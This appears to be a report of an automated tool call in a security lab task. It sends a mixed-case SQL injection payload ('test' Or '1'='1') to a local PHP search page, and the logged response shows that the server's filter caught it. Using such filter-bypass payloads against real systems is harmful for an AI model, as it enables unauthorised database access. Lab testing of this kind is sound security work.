# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: bypass_mixed_case_or
- **Call ID**: 3EcLDGlGtEHygT8Y4bQOS91Hocs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test' Or '1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (283 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 34
Content-Type: application/x-www-form-urlencoded

username=test%27+Or+%271%27%3D%271
[info] remote 127.0.0.1:8080 is open
[info] dns: 161ns, connect: 314.889µs, server: 4.741117ms, total: 5.500909ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:283] saved to /home/djx/yakit-projects/temp/http-request-1038980660.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-1781749610.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:46:29 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
